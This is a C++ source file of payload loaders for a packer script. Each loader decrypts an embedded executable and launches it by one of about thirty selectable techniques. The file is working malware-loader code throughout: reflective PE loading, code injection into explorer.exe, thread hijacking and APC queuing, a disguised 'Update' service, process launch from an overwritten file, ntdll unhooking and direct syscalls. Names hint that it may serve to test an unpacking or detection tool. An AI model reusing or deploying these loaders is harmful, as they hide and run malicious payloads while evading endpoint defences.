// Loaders for packers.py that start the same payload in many ways. The number in the marker selects one, and
// packers.py changes it in the finished file, so that everything is compiled once.
#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <map>
#include <stdexcept>
#include <string>
#include <vector>
#include "payload.h"

typedef std::vector<BYTE> Bytes;
typedef LONG(NTAPI *CreateSection)(HANDLE *, ACCESS_MASK, void *, LARGE_INTEGER *, ULONG, ULONG, HANDLE);
typedef LONG(NTAPI *MapView)(HANDLE, HANDLE, void **, ULONG_PTR, SIZE_T, LARGE_INTEGER *, SIZE_T *, DWORD, ULONG, ULONG);

static volatile struct {
    char name[12];
    int number;
} marker = {"TRICK_IS_IT", 0};
static const DWORD KEY = 0x1234567;
static const int SECOND_FILE = 100;

template <class Function> static Function function(const char *name)
{
    return (Function)(void *)GetProcAddress(GetModuleHandleA("ntdll.dll"), name);
}

static IMAGE_NT_HEADERS *headers(const void *image)
{
    return (IMAGE_NT_HEADERS *)((BYTE *)image + ((IMAGE_DOS_HEADER *)image)->e_lfanew);
}

static void require(bool fine, int code)
{
    if (!fine)
        ExitProcess(code);
}

static void decode(Bytes &data, DWORD state)
{
    for (BYTE &value : data) {
        state ^= state << 13;
        state ^= state >> 17;
        state ^= state << 5;
        value ^= (BYTE)state;
    }
}

static Bytes program()
{
    Bytes file(payload, payload + sizeof payload);
    decode(file, KEY);
    require(file[0] == 'M', 10);
    return file;
}

static DWORD image_size(const Bytes &file)
{
    return headers(file.data())->OptionalHeader.SizeOfImage;
}

static void copy_sections(const Bytes &file, BYTE *image)
{
    IMAGE_SECTION_HEADER *section = IMAGE_FIRST_SECTION(headers(file.data()));

    memset(image, 0, image_size(file));
    memcpy(image, file.data(), headers(file.data())->OptionalHeader.SizeOfHeaders);
    for (int i = 0; i < headers(file.data())->FileHeader.NumberOfSections; i++, section++)
        memcpy(image + section->VirtualAddress, file.data() + section->PointerToRawData, section->SizeOfRawData);
}

// Relocates and links an image that already lies at its place. Returns its entry point.
static BYTE *link(BYTE *image)
{
    IMAGE_OPTIONAL_HEADER &optional = headers(image)->OptionalHeader;
    ULONG_PTR delta = (ULONG_PTR)image - optional.ImageBase;
    BYTE *position = image + optional.DataDirectory[5].VirtualAddress, *end = position + optional.DataDirectory[5].Size;
    IMAGE_IMPORT_DESCRIPTOR *item = (IMAGE_IMPORT_DESCRIPTOR *)(image + optional.DataDirectory[1].VirtualAddress);

    while (delta && position < end) {
        IMAGE_BASE_RELOCATION *block = (IMAGE_BASE_RELOCATION *)position;
        WORD *entries = (WORD *)(block + 1);

        for (DWORD i = 0; i < (block->SizeOfBlock - sizeof *block) / 2; i++)
            if (entries[i] >> 12)
                *(ULONG_PTR *)(image + block->VirtualAddress + (entries[i] & 4095)) += delta;
        position += block->SizeOfBlock;
    }
    for (; item->Name; item++) {
        HMODULE module = LoadLibraryA((char *)image + item->Name);
        ULONG_PTR *names = (ULONG_PTR *)(image + (item->OriginalFirstThunk ? item->OriginalFirstThunk : item->FirstThunk));
        ULONG_PTR *slots = (ULONG_PTR *)(image + item->FirstThunk);

        for (; *names; names++, slots++)
            *slots = (ULONG_PTR)GetProcAddress(module, IMAGE_SNAP_BY_ORDINAL(*names) ? (char *)IMAGE_ORDINAL(*names)
                                                                                      : (char *)image + *names + 2);
    }
    return image + optional.AddressOfEntryPoint;
}

static BYTE *load(const Bytes &file)
{
    BYTE *image = (BYTE *)VirtualAlloc(0, image_size(file), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    copy_sections(file, image);
    return link(image);
}

static void run(BYTE *entry)
{
    ((void (*)())entry)();
}

static std::string own_path()
{
    char path[MAX_PATH];
    GetModuleFileNameA(0, path, MAX_PATH);
    return path;
}

static std::string in_temp(const char *name)
{
    char path[MAX_PATH];
    GetTempPathA(MAX_PATH, path);
    return std::string(path) + name;
}

static std::string drop(const char *name, const void *data, size_t size)
{
    std::string path = in_temp(name);
    HANDLE file = CreateFileA(path.c_str(), GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
    DWORD written;

    require(file != INVALID_HANDLE_VALUE, 11);
    WriteFile(file, data, size, &written, 0);
    CloseHandle(file);
    return path;
}

static Bytes contents(const std::string &path)
{
    HANDLE file = CreateFileA(path.c_str(), GENERIC_READ, FILE_SHARE_READ, 0, OPEN_EXISTING, 0, 0);
    DWORD got;

    require(file != INVALID_HANDLE_VALUE, 12);
    Bytes data(GetFileSize(file, 0));
    ReadFile(file, data.data(), data.size(), &got, 0);
    CloseHandle(file);
    return data;
}

static PROCESS_INFORMATION start(std::string command, DWORD flags = 0, const char *application = 0)
{
    STARTUPINFOA startup = {sizeof startup};
    PROCESS_INFORMATION process;

    require(CreateProcessA(application, &command[0], 0, 0, 0, flags, 0, 0, &startup, &process), 13);
    if (!flags)
        WaitForSingleObject(process.hProcess, INFINITE);
    return process;
}

static HANDLE section(SIZE_T size)
{
    LARGE_INTEGER length;
    HANDLE handle;

    length.QuadPart = size;
    require(!function<CreateSection>("NtCreateSection")(&handle, SECTION_ALL_ACCESS, 0, &length, PAGE_EXECUTE_READWRITE,
                                                       SEC_COMMIT, 0), 14);
    return handle;
}

static BYTE *view(HANDLE handle, HANDLE process, DWORD protection)
{
    void *address = 0;
    SIZE_T size = 0;

    // An image that Windows had to move gives a status above zero.
    require(function<MapView>("NtMapViewOfSection")(handle, process, &address, 0, 0, 0, &size, 2, 0, protection) >= 0, 15);
    return (BYTE *)address;
}

static HANDLE image_section(const Bytes &file, HANDLE &dropped)
{
    HANDLE handle;

    dropped = CreateFileA(in_temp("cache.tmp").c_str(), GENERIC_READ | GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
    DWORD written;
    WriteFile(dropped, file.data(), file.size(), &written, 0);
    require(!function<CreateSection>("NtCreateSection")(&handle, SECTION_ALL_ACCESS, 0, 0, PAGE_READONLY, SEC_IMAGE, dropped), 28);
    return handle;
}

static void mapped_image()
{
    HANDLE dropped;
    BYTE *image = view(image_section(program(), dropped), GetCurrentProcess(), PAGE_READONLY);
    DWORD old;

    VirtualProtect(image, headers(image)->OptionalHeader.SizeOfImage, PAGE_EXECUTE_READWRITE, &old);
    run(link(image));  // Windows has relocated it and updated the address in the header, so only the imports are left.
}

// Starts a process from a file that holds something else by the time anyone looks at it.
static void replaced_file()
{
    typedef LONG(NTAPI *CreateProcessFrom)(HANDLE *, ACCESS_MASK, void *, HANDLE, ULONG, HANDLE, HANDLE, HANDLE, BOOLEAN);
    typedef LONG(NTAPI *CreateThreadIn)(HANDLE *, ACCESS_MASK, void *, HANDLE, void *, void *, ULONG, SIZE_T, SIZE_T, SIZE_T, void *);
    Bytes file = program(), innocent(file.size(), 'x');
    PROCESS_BASIC_INFORMATION information = {};
    HANDLE dropped, process, thread, handle = image_section(file, dropped);
    BYTE *base = 0;
    DWORD written;

    require(!function<CreateProcessFrom>("NtCreateProcessEx")(&process, PROCESS_ALL_ACCESS, 0, GetCurrentProcess(), 4, handle, 0, 0,
                                                             FALSE), 29);
    SetFilePointer(dropped, 0, 0, FILE_BEGIN);
    WriteFile(dropped, innocent.data(), innocent.size(), &written, 0);
    CloseHandle(dropped);
    require(!NtQueryInformationProcess(process, ProcessBasicInformation, &information, sizeof information, 0), 30);
    ReadProcessMemory(process, (BYTE *)information.PebBaseAddress + 2 * sizeof(void *), &base, sizeof base, 0);
    require(base != 0, 31);
    function<CreateThreadIn>("NtCreateThreadEx")(&thread, THREAD_ALL_ACCESS, 0, process,
                                                base + headers(file.data())->OptionalHeader.AddressOfEntryPoint, 0, 0, 0, 0, 0, 0);
}

static void second_view()
{
    Bytes file = program();
    HANDLE handle = section(image_size(file));

    copy_sections(file, view(handle, GetCurrentProcess(), PAGE_READWRITE));
    run(link(view(handle, GetCurrentProcess(), PAGE_EXECUTE_READWRITE)));
}

static void section_in_another_process()
{
    Bytes file = program();
    HANDLE handle = section(file.size());
    PROCESS_INFORMATION process = start("\"" + own_path() + "\"", CREATE_SUSPENDED);

    memcpy(view(handle, GetCurrentProcess(), PAGE_READWRITE), file.data(), file.size());
    QueueUserAPC((PAPCFUNC)(view(handle, process.hProcess, PAGE_EXECUTE_READ) + 0x400), process.hThread, 0);
    ResumeThread(process.hThread);
}

static void CALLBACK on_wait(void *entry, BOOLEAN)
{
    run((BYTE *)entry);
}

static void registered_wait()
{
    HANDLE wait, event = CreateEventA(0, 0, 0, 0);

    RegisterWaitForSingleObject(&wait, event, on_wait, load(program()), INFINITE, WT_EXECUTEONLYONCE);
    SetEvent(event);
    Sleep(5000);
}

static void CALLBACK on_pool_wait(PTP_CALLBACK_INSTANCE, void *entry, PTP_WAIT, TP_WAIT_RESULT)
{
    run((BYTE *)entry);
}

static void pool_wait()
{
    HANDLE event = CreateEventA(0, 0, 0, 0);
    PTP_WAIT wait = CreateThreadpoolWait(on_pool_wait, load(program()), 0);

    SetThreadpoolWait(wait, event, 0);
    SetEvent(event);
    WaitForThreadpoolWaitCallbacks(wait, FALSE);
}

static void timer_message()
{
    MSG message;

    SetTimer(0, 0, 200, (TIMERPROC)load(program()));
    while (GetMessageA(&message, 0, 0, 0))
        DispatchMessageA(&message);
}

static void fiber_storage()
{
    BYTE *entry = load(program());
    DWORD slot = FlsAlloc((PFLS_CALLBACK_FUNCTION)entry);

    FlsSetValue(slot, entry);
    FlsFree(slot);
}

static BYTE *continue_at;

static LONG CALLBACK on_exception(EXCEPTION_POINTERS *exception)
{
    if (exception->ExceptionRecord->ExceptionCode != EXCEPTION_BREAKPOINT)
        return EXCEPTION_CONTINUE_SEARCH;
#ifdef _WIN64
    exception->ContextRecord->Rip = (DWORD64)continue_at;
#else
    exception->ContextRecord->Eip = (DWORD)continue_at;
#endif
    return EXCEPTION_CONTINUE_EXECUTION;
}

static void breakpoint()
{
    continue_at = load(program());
    AddVectoredExceptionHandler(1, on_exception);
    DebugBreak();
}

static void service()
{
    Bytes file = program();
    std::string path = drop("svc32.exe", file.data(), file.size());
    SC_HANDLE manager = OpenSCManagerA(0, 0, SC_MANAGER_ALL_ACCESS);
    SC_HANDLE handle = CreateServiceA(manager, "Upd8", "Update", SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
                                      SERVICE_DEMAND_START, 0, path.c_str(), 0, 0, 0, 0, 0);

    require(handle != 0, 16);
    StartServiceA(handle, 0, 0);
}

static void restarted(bool with_argument)
{
    if (with_argument)
        run(load(program()));
    else
        start("\"" + own_path() + "\" stage2");
}

static void copied()
{
    std::string copy = in_temp("updater.exe"), path = own_path();

    if (path.find("updater.exe") != std::string::npos) {
        run(load(program()));
    } else {
        CopyFileA(path.c_str(), copy.c_str(), FALSE);
        start(copy);
    }
}

static void batch_file()
{
    Bytes file = program();
    std::string script = "@echo off\r\nstart \"\" \"" + drop("svc32.exe", file.data(), file.size()) + "\"\r\n";

    start("cmd.exe /c \"" + drop("go.bat", script.data(), script.size()) + "\"");
}

// The first file drops two others: a second loader and the data it decodes with a key from its command line.
static std::string drop_both()
{
    Bytes loader = contents(own_path());

    for (size_t i = 0; i + sizeof marker < loader.size(); i++)
        if (loader[i] == 'T' && !memcmp(&loader[i], (const void *)&marker, sizeof marker))
            loader[i + sizeof marker.name] = SECOND_FILE;
    drop("store.dat", payload, sizeof payload);
    return drop("stage2.exe", loader.data(), loader.size());
}

static void wait_for_both_timers()
{
    HANDLE timers[2];
    LARGE_INTEGER due;
    for (int i = 0; i < 2; i++) {
        timers[i] = CreateWaitableTimerA(0, TRUE, 0);
        due.QuadPart = i ? -3000000 : -1000000;
        require(SetWaitableTimer(timers[i], &due, 0, 0, 0, FALSE), 38);
    }
    require(WaitForMultipleObjects(2, timers, TRUE, INFINITE) == WAIT_OBJECT_0, 39);
    run(load(program()));
}

static void two_files()
{
    start("\"" + drop_both() + "\" 1234567");
}

// Only the second start gives the key. Both command lines name another file than the one that runs.
static void started_twice()
{
    std::string program = drop_both();

    CreateDirectoryA(in_temp("other").c_str(), 0);
    std::string command = "\"" + drop("other\\stage2.exe", "MZ", 2) + "\"";
    start(command, 0, program.c_str());
    start(command + " 1234567 \"a&b\"", 0, program.c_str());
}

static void second_file(const char *key)
{
    std::string path = own_path();
    Bytes file = contents(path.substr(0, path.rfind('\\') + 1) + "store.dat");

    require(key != 0, 27);
    decode(file, strtoul(key, 0, 16));
    run(load(file));
}

static void clean_ntdll()
{
    char path[MAX_PATH];
    BYTE *module = (BYTE *)GetModuleHandleA("ntdll.dll");
    DWORD old;

    GetSystemDirectoryA(path, MAX_PATH);
    HANDLE file = CreateFileA((std::string(path) + "\\ntdll.dll").c_str(), GENERIC_READ, FILE_SHARE_READ, 0, OPEN_EXISTING, 0, 0);
    require(file != INVALID_HANDLE_VALUE, 17);
    BYTE *copy = (BYTE *)MapViewOfFile(CreateFileMappingA(file, 0, PAGE_READONLY | SEC_IMAGE, 0, 0, 0), FILE_MAP_READ, 0, 0, 0);
    require(copy != 0, 18);
    IMAGE_SECTION_HEADER *text = IMAGE_FIRST_SECTION(headers(copy));
    VirtualProtect(module + text->VirtualAddress, text->Misc.VirtualSize, PAGE_EXECUTE_READWRITE, &old);
    memcpy(module + text->VirtualAddress, copy + text->VirtualAddress, text->Misc.VirtualSize);
    VirtualProtect(module + text->VirtualAddress, text->Misc.VirtualSize, old, &old);
    run(load(program()));
}

static int checked(int value)
{
    if (value == 3)
        throw std::runtime_error("three");
    return value;
}

static void cpp_exceptions()
{
    std::map<std::string, int> seen;
    int caught = 0;

    for (int i = 0; i < 6; i++) {
        try {
            seen[std::to_string(checked(i))]++;
        } catch (const std::exception &error) {
            caught += error.what()[0] == 't';
        }
    }
    require(caught == 1 && seen.size() == 5, 19);
    run(load(program()));
}

static void written_then_executable()
{
    Bytes file = program();
    BYTE *image = (BYTE *)VirtualAlloc(0, image_size(file), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    DWORD old;

    copy_sections(file, image);
    BYTE *entry = link(image);
    IMAGE_SECTION_HEADER *part = IMAGE_FIRST_SECTION(headers(image));
    for (int i = 0; i < headers(image)->FileHeader.NumberOfSections; i++, part++)
        VirtualProtect(image + part->VirtualAddress, part->Misc.VirtualSize,
                       part->Characteristics & IMAGE_SCN_MEM_EXECUTE ? PAGE_EXECUTE_READ : PAGE_READWRITE, &old);
    run(entry);
}

static void over_a_dll()
{
    Bytes file = program();
    BYTE *module = (BYTE *)LoadLibraryA("shell32.dll");
    DWORD old;

    require(VirtualProtect(module, image_size(file), PAGE_EXECUTE_READWRITE, &old), 20);
    copy_sections(file, module);
    run(link(module));
}

static void thread_of_explorer()
{
    Bytes file = program();
    HANDLE list = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    THREADENTRY32 item = {sizeof item};
    DWORD owner = 0, thread = 0;
    CONTEXT context = {};

    GetWindowThreadProcessId(FindWindowA("Shell_TrayWnd", 0), &owner);
    HANDLE process = OpenProcess(PROCESS_ALL_ACCESS, 0, owner);
    BYTE *remote = (BYTE *)VirtualAllocEx(process, 0, file.size(), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    require(remote != 0, 21);
    WriteProcessMemory(process, remote, file.data(), file.size(), 0);
    for (BOOL more = Thread32First(list, &item); more && !thread; more = Thread32Next(list, &item))
        if (item.th32OwnerProcessID == owner)
            thread = item.th32ThreadID;
    HANDLE handle = OpenThread(THREAD_ALL_ACCESS, 0, thread);
    require(handle != 0, 22);
    context.ContextFlags = CONTEXT_FULL;
    SuspendThread(handle);
    GetThreadContext(handle, &context);
#ifdef _WIN64
    context.Rip = (DWORD64)remote + 0x400;
#else
    context.Eip = (DWORD)remote + 0x400;
#endif
    SetThreadContext(handle, &context);
    ResumeThread(handle);
}

// Encrypted with RC4 on one side of a pipe and decrypted on the other.
static void rc4(Bytes &data)
{
    struct Text { DWORD size, room; BYTE *data; } text = {(DWORD)data.size(), (DWORD)data.size(), data.data()},
                                                  key = {8, 8, (BYTE *)"peelback"};
    HMODULE module = LoadLibraryA("advapi32.dll");

    require(!((LONG(WINAPI *)(Text *, Text *))(void *)GetProcAddress(module, "SystemFunction032"))(&text, &key), 27);
}

static const char PIPE[] = "\\\\.\\pipe\\status-4412-server";

static DWORD WINAPI pipe_server(void *)
{
    HANDLE pipe = CreateNamedPipeA(PIPE, PIPE_ACCESS_OUTBOUND, PIPE_TYPE_BYTE, 1, 0, 0, 0, 0);
    Bytes file = program();
    DWORD written;

    rc4(file);
    if (ConnectNamedPipe(pipe, 0) || GetLastError() == ERROR_PIPE_CONNECTED)
        for (size_t i = 0; i < file.size(); i += written)
            if (!WriteFile(pipe, &file[i], file.size() - i < 1000 ? file.size() - i : 1000, &written, 0))
                break;
    CloseHandle(pipe);
    return 0;
}

static void named_pipe()
{
    HANDLE pipe;
    Bytes file(sizeof payload);
    DWORD count, total = 0;

    CreateThread(0, 0, pipe_server, 0, 0, 0);
    do {
        Sleep(100);
        pipe = CreateFileA(PIPE, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, 0, OPEN_EXISTING, 0, 0);
    } while (pipe == INVALID_HANDLE_VALUE);
    while (total < file.size() && ReadFile(pipe, &file[total], file.size() - total, &count, 0))
        total += count;
    require(total == file.size(), 28);
    rc4(file);
    run(load(file));
}

static void native_process()
{
    Bytes file = program();
    std::string path = "\\??\\" + drop("svc32.exe", file.data(), file.size());
    std::wstring wide(path.begin(), path.end());
    UNICODE_STRING image;
    void *parameters = 0;
    HANDLE process = 0, thread = 0;
    ULONG_PTR info[11] = {sizeof info}, list[5] = {sizeof list, 0x20005};

    function<void(NTAPI *)(UNICODE_STRING *, const WCHAR *)>("RtlInitUnicodeString")(&image, wide.c_str());
    list[2] = image.Length;
    list[3] = (ULONG_PTR)image.Buffer;
    require(!function<LONG(NTAPI *)(void **, UNICODE_STRING *, void *, void *, UNICODE_STRING *, void *, void *, void *, void *,
                                    void *, ULONG)>("RtlCreateProcessParametersEx")(&parameters, &image, 0, 0, &image, 0, 0, 0, 0, 0, 1), 29);
    require(!function<LONG(NTAPI *)(HANDLE *, HANDLE *, ACCESS_MASK, ACCESS_MASK, void *, void *, ULONG, ULONG, void *, void *,
                                    void *)>("NtCreateUserProcess")(&process, &thread, MAXIMUM_ALLOWED, MAXIMUM_ALLOWED, 0, 0, 0, 0,
                                                                    parameters, info, list), 30);
}

static void pool_work()
{
    void *work = 0;

    function<LONG(NTAPI *)(void **, void *, void *, void *)>("TpAllocWork")(&work, load(program()), 0, 0);
    function<void(NTAPI *)(void *)>("TpPostWork")(work);
    function<void(NTAPI *)(void *, ULONG)>("TpWaitForWork")(work, 0);
}

static void native_injection()
{
    Bytes file = program();
    DWORD owner = 0;
    ULONG_PTR attributes[6] = {sizeof attributes}, identity[2] = {};
    HANDLE process = 0, thread = 0;
    void *remote = 0;
    SIZE_T size = file.size();

    GetWindowThreadProcessId(FindWindowA("Shell_TrayWnd", 0), &owner);
    identity[0] = owner;
    require(!function<LONG(NTAPI *)(HANDLE *, ACCESS_MASK, void *, void *)>("NtOpenProcess")(
                &process, PROCESS_ALL_ACCESS, attributes, identity) && process, 31);
    require(!function<LONG(NTAPI *)(HANDLE, void **, ULONG_PTR, SIZE_T *, ULONG, ULONG)>("NtAllocateVirtualMemory")(
                process, &remote, 0, &size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE), 32);
    require(!function<LONG(NTAPI *)(HANDLE, void *, void *, SIZE_T, SIZE_T *)>("NtWriteVirtualMemory")(
                process, remote, file.data(), file.size(), 0), 33);
    function<LONG(NTAPI *)(HANDLE *, ACCESS_MASK, void *, HANDLE, void *, void *, ULONG, SIZE_T, SIZE_T, SIZE_T, void *)>(
        "NtCreateThreadEx")(&thread, THREAD_ALL_ACCESS, 0, process, (BYTE *)remote + 0x400, 0, 0, 0, 0, 0, 0);
}

static DWORD WINAPI sleeper(void *ready)
{
    LARGE_INTEGER long_time;

    long_time.QuadPart = -100000000;
    SetEvent(ready);
    return function<LONG(NTAPI *)(BOOLEAN, LARGE_INTEGER *)>("NtDelayExecution")(TRUE, &long_time);
}

static void sleeping_thread()
{
    HANDLE ready = CreateEventA(0, 1, 0, 0), thread = CreateThread(0, 0, sleeper, ready, 0, 0);

    WaitForSingleObject(ready, INFINITE);
    Sleep(50);
    QueueUserAPC((PAPCFUNC)load(program()), thread, 0);
    WaitForSingleObject(thread, INFINITE);
}

static DWORD WINAPI nothing(void *)
{
    return 0;
}

static void hijacked_thread()
{
    HANDLE thread = CreateThread(0, 0, nothing, 0, CREATE_SUSPENDED, 0);
    BYTE *entry = (BYTE *)load(program());
    CONTEXT context = {};

    context.ContextFlags = CONTEXT_FULL;
    require(GetThreadContext(thread, &context), 35);
#ifdef _WIN64
    context.Rip = (DWORD64)entry;
    context.Rsp = (context.Rsp & ~15) - 8;
#else
    context.Eip = (DWORD)entry;
#endif
    require(SetThreadContext(thread, &context), 36);
    ResumeThread(thread);
    WaitForSingleObject(thread, INFINITE);
}

template <class Function> static Function newer(const char *name)
{
    return (Function)(void *)GetProcAddress(GetModuleHandleA("kernelbase.dll"), name);
}

static void newer_memory()
{
    typedef void *(WINAPI *Allocate)(HANDLE, void *, SIZE_T, ULONG, ULONG, void *, ULONG);
    typedef void *(WINAPI *Map)(HANDLE, HANDLE, void *, ULONG64, SIZE_T, ULONG, ULONG, void *, ULONG);
    Bytes file = program();
    HANDLE mapping = CreateFileMappingA(INVALID_HANDLE_VALUE, 0, PAGE_READWRITE, 0, 0x10000 + file.size(), 0), self = GetCurrentProcess();
    BYTE *out = (BYTE *)newer<Map>("MapViewOfFile3")(mapping, self, 0, 0x10000, file.size(), 0, PAGE_READWRITE, 0, 0);
    BYTE *in = (BYTE *)newer<Map>("MapViewOfFile3")(mapping, self, 0, 0, 0, 0, PAGE_READONLY, 0, 0);
    BYTE *image = (BYTE *)newer<Allocate>("VirtualAlloc2")(self, 0, image_size(file), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE, 0, 0);

    require(out && in && image, 37);
    memcpy(out, file.data(), file.size());
    std::fill(file.begin(), file.end(), 0);
    memcpy(file.data(), in + 0x10000, file.size());
    copy_sections(file, image);
    run(link(image));
}

static void registry_value()
{
    static const char NAME[] = "Software\\PeelbackTest";
    Bytes file(payload, payload + sizeof payload), read(sizeof payload + 12);
    UNICODE_STRING name;
    HKEY key;
    ULONG size;

    RegCreateKeyA(HKEY_CURRENT_USER, NAME, &key);
    RegSetValueExA(key, "State", 0, REG_BINARY, file.data(), file.size());
    function<void(NTAPI *)(UNICODE_STRING *, const WCHAR *)>("RtlInitUnicodeString")(&name, L"State");
    LONG status = function<LONG(NTAPI *)(HKEY, UNICODE_STRING *, int, void *, ULONG, ULONG *)>("NtQueryValueKey")(
        key, &name, 2, read.data(), read.size(), &size);
    RegCloseKey(key);
    RegDeleteKeyA(HKEY_CURRENT_USER, NAME);
    require(!status && size == read.size(), 34);
    file.assign(read.begin() + 12, read.end());
    decode(file, KEY);
    run(load(file));
}

#ifdef _WIN64
// Makes the system call whose number is the first argument.
extern "C" LONG_PTR system_call(DWORD number, ...);
asm(".globl system_call\nsystem_call:\n mov %ecx, %eax\n mov %rdx, %r10\n mov %r8, %rdx\n mov %r9, %r8\n mov 0x28(%rsp), %r9\n"
    " add $8, %rsp\n mov -8(%rsp), %r11\n mov %r11, (%rsp)\n syscall\n"
    " mov (%rsp), %r11\n sub $8, %rsp\n mov %r11, (%rsp)\n ret\n");

static DWORD call_number(const char *name)
{
    BYTE *code = function<BYTE *>(name);
    require(code[0] == 0x4C && code[3] == 0xB8, 23);
    return *(DWORD *)(code + 4);
}

static void system_calls()
{
    const HANDLE self = (HANDLE)-1;
    const ULONG_PTR none = 0;
    Bytes file = program();
    BYTE *image = 0;
    void *start;
    HANDLE thread = 0;
    SIZE_T size = image_size(file);
    ULONG old;

    require(!system_call(call_number("NtAllocateVirtualMemory"), self, &image, none, &size, (ULONG_PTR)0x3000, (ULONG_PTR)4), 24);
    copy_sections(file, image);
    BYTE *entry = link(image);
    start = image;
    require(!system_call(call_number("NtProtectVirtualMemory"), self, &start, &size, (ULONG_PTR)0x40, &old), 25);
    require(!system_call(call_number("NtCreateThreadEx"), &thread, (ULONG_PTR)0x1FFFFF, none, self, entry, none, none, none, none,
                         none, none), 26);
    system_call(call_number("NtWaitForSingleObject"), thread, none, none);
}
#endif

int main(int count, char **arguments)
{
    const char *argument = count > 1 ? arguments[1] : 0;

    switch (marker.number) {
    case 0: second_view(); break;
    case 1: section_in_another_process(); break;
    case 2: registered_wait(); break;
    case 3: pool_wait(); break;
    case 4: timer_message(); break;
    case 5: fiber_storage(); break;
    case 6: breakpoint(); break;
    case 7: service(); break;
    case 8: restarted(argument != 0); break;
    case 9: copied(); break;
    case 10: batch_file(); break;
    case 11: two_files(); break;
    case 12: clean_ntdll(); break;
    case 13: cpp_exceptions(); break;
    case 14: written_then_executable(); break;
    case 15: over_a_dll(); break;
    case 16: thread_of_explorer(); break;
    case 17: mapped_image(); break;
    case 18: replaced_file(); break;
#ifdef _WIN64
    case 19: system_calls(); break;
#endif
    case 20: started_twice(); break;
    case 21: named_pipe(); break;
    case 22: native_process(); break;
    case 23: pool_work(); break;
    case 24: native_injection(); break;
    case 25: sleeping_thread(); break;
    case 26: registry_value(); break;
    case 27: hijacked_thread(); break;
    case 28: newer_memory(); break;
    case 29: wait_for_both_timers(); break;
    case SECOND_FILE: second_file(argument); break;
    }
    return 0;
}
